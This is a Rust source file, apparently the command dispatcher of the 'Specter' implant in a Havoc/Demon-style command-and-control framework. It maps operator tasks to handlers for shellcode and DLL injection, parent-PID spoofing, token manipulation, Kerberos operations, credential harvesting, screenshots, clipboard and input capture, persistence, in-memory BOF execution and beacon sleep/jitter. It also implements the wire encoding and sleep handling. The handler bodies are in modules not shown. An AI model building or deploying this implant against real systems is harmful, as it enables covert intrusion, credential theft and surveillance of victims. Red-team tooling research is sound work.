//! Command dispatch and handler implementations for the Specter agent.
//!
//! Routes incoming server task packages to platform-native handler functions and
//! assembles the response payloads consumed by the Rust teamserver.
//!
//! # Wire endianness
//!
//! * **Server → agent** (incoming task payload): integers are **little-endian**
//!   (`binary.LittleEndian` in the Go teamserver's `BuildPayloadMessage`).
//! * **Agent → server** (outgoing response payload — outer envelope)**:
//!   `command_id`, `request_id`, and the encrypted `payload_len` prefix are
//!   **big-endian** per the Demon wire protocol (consumed by `parse_callback_packages`).
//! * **Agent → server** (outgoing response payload — inner content)**:
//!   All callback payload *fields* (process entries, sleep values, FS paths,
//!   upload/download headers and chunks, MemFile acks, …) are **little-endian**
//!   so they are compatible with the Rust teamserver's
//!   `CallbackParser::read_u32` / `read_u64` / `read_bytes` / `read_utf16`
//!   methods used on the ECDH callback path.
//!
//! 注意：外层信封（`command_id`、`request_id`、加密后的 `payload_len`）仍是
//! 大端，改动内层字段时不要波及信封编码。

mod wire;
pub(crate) use wire::{
    decode_utf16le_null, parse_bytes_le, parse_u32_le, parse_u64_le, write_bytes_le, write_ptr_le,
    write_u32_le, write_utf16le,
};
#[cfg(test)]
pub(crate) use wire::{write_ptr_be, write_utf16le_be};

#[cfg(any(test, not(windows)))]
mod assembly;
pub(crate) mod asset;
mod chunk_bof;
pub(crate) mod clipboard;
mod config;
mod filesystem;
mod harvest;
mod inject;
pub(crate) mod input;
#[cfg(any(test, not(windows)))]
mod kerberos;
mod kerberos_entry;
#[cfg(any(test, not(windows)))]
mod network;
mod network_entry;
#[cfg(any(test, not(windows)))]
mod persist;
#[cfg(all(windows, target_arch = "x86_64"))]
mod persist_entry;
mod process;
mod screenshot;
#[cfg(any(test, not(windows)))]
mod token;
mod token_entry;
mod transfer;
#[cfg(any(test, not(windows)))]
mod uninstall;
#[cfg(all(windows, target_arch = "x86_64"))]
mod uninstall_entry;

use std::collections::HashMap;

use std::sync::{Arc, Mutex};

use red_cell_common::demon::{DemonCallback, DemonCommand, DemonPackage};
use red_cell_common::transport::kcp::KcpSession;
use tracing::{info, warn};

use crate::coffeeldr::BofOutputQueue;
use crate::config::SpecterConfig;
use crate::download::DownloadTracker;
use crate::job::JobStore;
use crate::token::TokenVault;

/// Legacy store type kept for the test-only `CommandPsImport` handler.
#[cfg(any(test, not(windows)))]
pub type PsScriptStore = Vec<u8>;
/// Release builds carry no PowerShell script staging state.
#[cfg(all(windows, not(test)))]
pub type PsScriptStore = ();

// ─── In-memory file staging ─────────────────────────────────────────────────

/// 单个 `CommandMemFile` 声明大小的硬上限（16 MiB）。
///
/// `CommandAsset` 已是 BOF/插件的主要下发通道；普通 `CommandFs/Upload`
/// 只需小的内存态暂存。超过该上限的声明直接拒绝，避免损坏载荷把 agent 撑爆。
const MAX_MEM_FILE_SIZE: u64 = 16 * 1024 * 1024;

/// 所有内存态 MemFile 条目的累计声明大小上限（32 MiB）。
const MAX_MEMFILE_MEMORY_TOTAL: usize = 32 * 1024 * 1024;

/// `CommandMemFile` 分块拼装的纯内存暂存条目。
#[derive(Debug)]
pub struct MemFile {
    /// 首个分块声明的总字节数。
    expected_size: usize,
    /// 已接收字节。
    data: Vec<u8>,
}

impl MemFile {
    /// 按 `expected_size` 创建内存条目。
    pub fn new(expected_size: usize) -> Option<Self> {
        Some(Self { expected_size, data: Vec::with_capacity(expected_size) })
    }

    /// 直接构造一个已持有 `data` 的条目（主要用于单测）。
    pub fn from_memory(expected_size: usize, data: Vec<u8>) -> Self {
        Self { expected_size, data }
    }

    /// 追加一个分块；超过声明值则截断。
    fn append(&mut self, chunk: &[u8]) {
        self.data.extend_from_slice(chunk);
        if self.data.len() > self.expected_size {
            self.data.truncate(self.expected_size);
        }
    }

    /// 首包声明的总大小（字节）。
    pub fn expected_size(&self) -> usize {
        self.expected_size
    }

    /// 已接收字节数。
    pub fn len(&self) -> usize {
        self.data.len()
    }

    /// 是否尚未收到任何字节。
    pub fn is_empty(&self) -> bool {
        self.data.is_empty()
    }

    /// 已接收字节数是否等于声明大小。
    pub fn is_complete(&self) -> bool {
        self.len() == self.expected_size
    }

    /// 把暂存内容整体取出为自有字节缓冲（仅非 Windows/测试遗留路径使用）。
    #[cfg(any(test, not(windows)))]
    fn into_data(self) -> Vec<u8> {
        self.data
    }

    /// 把暂存内容落到 `dest` 并消耗掉本条目。
    fn finish_to_path(self, dest: &std::path::Path) -> std::io::Result<usize> {
        std::fs::write(dest, &self.data)?;
        Ok(self.data.len().min(self.expected_size))
    }
}

/// teamserver 分配 ID 到暂存条目的映射表。
pub type MemFileStore = HashMap<u32, MemFile>;

// ─── Result type ─────────────────────────────────────────────────────────────

/// Outcome of dispatching one decoded task package.
#[derive(Debug)]
pub enum DispatchResult {
    /// Send one response packet to the server.
    Respond(Response),
    /// Send multiple response packets (e.g., proc-info + captured output).
    MultiRespond(Vec<Response>),
    /// 先把这条回包发出去，再干净地结束 Agent 进程。
    ///
    /// 卸载命令必须让操作员看到「哪些清掉了、哪些失败」，因此不能直接用
    /// [`DispatchResult::Exit`]（它不携带回包）。
    RespondThenExit(Response),
    /// Cleanly terminate the agent process.
    Exit,
    /// Nothing to send back (no-job, unrecognised command, parse error, …).
    Ignore,
}

/// A single pending agent → server response, ready to be wrapped in a callback
/// envelope and sent over the transport.
#[derive(Debug, Clone)]
pub struct Response {
    /// Demon command ID for the outgoing packet header.
    pub command_id: u32,
    /// Request ID to use for the callback.  When zero the agent loop falls back
    /// to the request ID from the originating task package.
    pub request_id: u32,
    /// Payload bytes already serialised in big-endian wire format.
    pub payload: Vec<u8>,
}

impl Response {
    pub(crate) fn new(cmd: DemonCommand, payload: Vec<u8>) -> Self {
        Self { command_id: cmd.into(), request_id: 0, payload }
    }
}

// ─── Helpers ─────────────────────────────────────────────────────────────────

/// Build a [`BeaconOutput`] / [`DemonCallback::ErrorMessage`] response so the
/// operator receives an immediate error rather than waiting on a task that will
/// never complete.
///
/// Payload wire format (all LE): `[callback_type: u32][len: u32][text bytes]`
fn unimplemented_command_response(cmd: DemonCommand) -> DispatchResult {
    let text = format!("unsupported command {cmd:?}");
    let mut payload = Vec::new();
    write_u32_le(&mut payload, u32::from(DemonCallback::ErrorMessage));
    write_bytes_le(&mut payload, text.as_bytes());
    DispatchResult::Respond(Response::new(DemonCommand::BeaconOutput, payload))
}

pub(crate) fn text_output_response(text: &str) -> DispatchResult {
    let mut payload = Vec::new();
    write_bytes_le(&mut payload, text.as_bytes());
    DispatchResult::Respond(Response::new(DemonCommand::CommandOutput, payload))
}

pub(crate) fn error_output_response(text: &str) -> DispatchResult {
    let mut payload = Vec::new();
    write_u32_le(&mut payload, u32::from(DemonCallback::ErrorMessage));
    write_bytes_le(&mut payload, text.as_bytes());
    DispatchResult::Respond(Response::new(DemonCommand::BeaconOutput, payload))
}

// ─── Top-level dispatch ───────────────────────────────────────────────────────

/// Route a single decoded [`DemonPackage`] to the appropriate handler.
///
/// The [`DispatchResult`] must be transmitted back to the server using the
/// `request_id` from the original package.
/// 兼容入口：不带 KCP 传输会话的派发（测试与旧调用点使用）。
pub fn dispatch(
    package: &DemonPackage,
    config: &mut SpecterConfig,
    token_vault: &mut TokenVault,
    downloads: &mut DownloadTracker,
    mem_files: &mut MemFileStore,
    job_store: &mut JobStore,
    ps_scripts: &mut PsScriptStore,
    bof_output_queue: &BofOutputQueue,
) -> DispatchResult {
    dispatch_with_transport(
        package,
        config,
        token_vault,
        downloads,
        mem_files,
        job_store,
        ps_scripts,
        bof_output_queue,
        None,
    )
}

/// 携带 KCP 传输会话的派发。
///
/// `CommandInlineExecute` 会把该会话交给 BOF 线程，供 `SlTransportSend/Recv`
/// 复用 2590 屏幕 UDP 通道；其它命令忽略它。
// 参数与 8 参 `dispatch` 基线对齐，只多一个 transport；拆成结构体会让所有
// 既有调用点跟着改，收益不抵成本，因此显式放开该 lint。
#[allow(clippy::too_many_arguments)]
pub fn dispatch_with_transport(
    package: &DemonPackage,
    config: &mut SpecterConfig,
    token_vault: &mut TokenVault,
    downloads: &mut DownloadTracker,
    mem_files: &mut MemFileStore,
    job_store: &mut JobStore,
    ps_scripts: &mut PsScriptStore,
    bof_output_queue: &BofOutputQueue,
    transport: Option<Arc<Mutex<KcpSession>>>,
) -> DispatchResult {
    let cmd = match DemonCommand::try_from(package.command_id) {
        Ok(c) => c,
        Err(_) => {
            warn!(command_id = package.command_id, "received unknown command ID — ignoring");
            return error_output_response(&format!(
                "specter: unknown command id {}",
                package.command_id
            ));
        }
    };

    info!(command = ?cmd, request_id = package.request_id, "dispatching command");

    match cmd {
        DemonCommand::CommandNoJob | DemonCommand::CommandGetJob => DispatchResult::Ignore,
        DemonCommand::CommandSleep => handle_sleep(&package.payload, config),
        DemonCommand::CommandFs => filesystem::handle_fs(
            &package.payload,
            package.request_id,
            downloads,
            mem_files,
            config.memory_alloc,
        ),
        DemonCommand::CommandTransfer => transfer::handle_transfer(&package.payload, downloads),
        DemonCommand::CommandProc => {
            process::handle_proc(&package.payload, package.request_id, config.memory_alloc)
        }
        DemonCommand::CommandProcList => {
            process::handle_proc_list(&package.payload, package.request_id, config.memory_alloc)
        }
        DemonCommand::CommandNet => network_entry::handle_net(&package.payload),
        DemonCommand::CommandToken => token_entry::handle_token(&package.payload, token_vault),
        DemonCommand::CommandMemFile => {
            filesystem::handle_memfile(&package.payload, package.request_id, mem_files)
        }
        DemonCommand::CommandInjectShellcode => {
            inject::handle_inject_shellcode(&package.payload, package.request_id, config)
        }
        DemonCommand::CommandInjectDll => {
            inject::handle_inject_dll(&package.payload, package.request_id, config.memory_alloc)
        }
        DemonCommand::CommandSpawnDll => {
            inject::handle_spawn_dll(&package.payload, package.request_id, config.memory_alloc)
        }
        DemonCommand::CommandProcPpidSpoof => {
            inject::handle_proc_ppid_spoof(&package.payload, config)
        }
        DemonCommand::CommandKerberos => kerberos_entry::handle_kerberos(&package.payload),
        DemonCommand::CommandConfig => config::handle_config(&package.payload, config),
        DemonCommand::CommandInlineExecute | DemonCommand::CommandPsImport => {
            #[cfg(any(test, not(windows)))]
            {
                if cmd == DemonCommand::CommandInlineExecute {
                    assembly::handle_inline_execute(
                        &package.payload,
                        package.request_id,
                        config,
                        mem_files,
                        job_store,
                        bof_output_queue,
                        transport.clone(),
                    )
                } else {
                    assembly::handle_ps_import(&package.payload, ps_scripts, mem_files)
                }
            }
            #[cfg(all(windows, not(test)))]
            {
                let _ = (config, mem_files, job_store, ps_scripts, bof_output_queue, &transport);
                unimplemented_command_response(cmd)
            }
        }
        DemonCommand::CommandHarvest => {
            harvest::handle_harvest(&package.payload, package.request_id, config.memory_alloc)
        }
        DemonCommand::CommandScreenshot => {
            screenshot::handle_screenshot(package.request_id, config.memory_alloc)
        }
        DemonCommand::CommandInput => input::handle_input(&package.payload, config.memory_alloc),
        DemonCommand::CommandClipboard => {
            clipboard::handle_clipboard(&package.payload, package.request_id, config.memory_alloc)
        }
        DemonCommand::CommandPackageDropped => filesystem::handle_package_dropped(
            &package.payload,
            package.request_id,
            downloads,
            mem_files,
        ),
        DemonCommand::CommandPersist => persist_entry::handle_persist(&package.payload),
        DemonCommand::CommandUninstall => uninstall_entry::handle_uninstall(&package.payload),
        DemonCommand::CommandAsset => asset::handle_asset(&package.payload),
        DemonCommand::CommandExit => DispatchResult::Exit,
        // These are agent-to-server callbacks; ignore if received from server.
        DemonCommand::CommandOutput | DemonCommand::BeaconOutput => DispatchResult::Ignore,
        _ => {
            info!(command = ?cmd, "unhandled command — returning error to operator");
            unimplemented_command_response(cmd)
        }
    }
}

// ─── COMMAND_SLEEP (11) ──────────────────────────────────────────────────────

/// Handle a `CommandSleep` task: update the sleep configuration and echo it back.
///
/// Incoming payload (LE): `[delay_ms: u32][jitter_pct: u32]`
/// Outgoing payload (LE): `[delay_ms: u32][jitter_pct: u32]`
fn handle_sleep(payload: &[u8], config: &mut SpecterConfig) -> DispatchResult {
    let mut offset = 0;

    let delay = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandSleep: failed to parse delay: {e}");
            return error_output_response(&format!("CommandSleep: failed to parse delay: {e}"));
        }
    };
    let jitter = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandSleep: failed to parse jitter: {e}");
            return error_output_response(&format!("CommandSleep: failed to parse jitter: {e}"));
        }
    };

    info!(delay_ms = delay, jitter_pct = jitter, "sleep interval updated");
    config.sleep_delay_ms = delay;
    config.sleep_jitter = jitter.min(100);

    let mut out = Vec::with_capacity(8);
    write_u32_le(&mut out, delay);
    write_u32_le(&mut out, jitter);
    DispatchResult::Respond(Response::new(DemonCommand::CommandSleep, out))
}

#[cfg(test)]
mod tests;
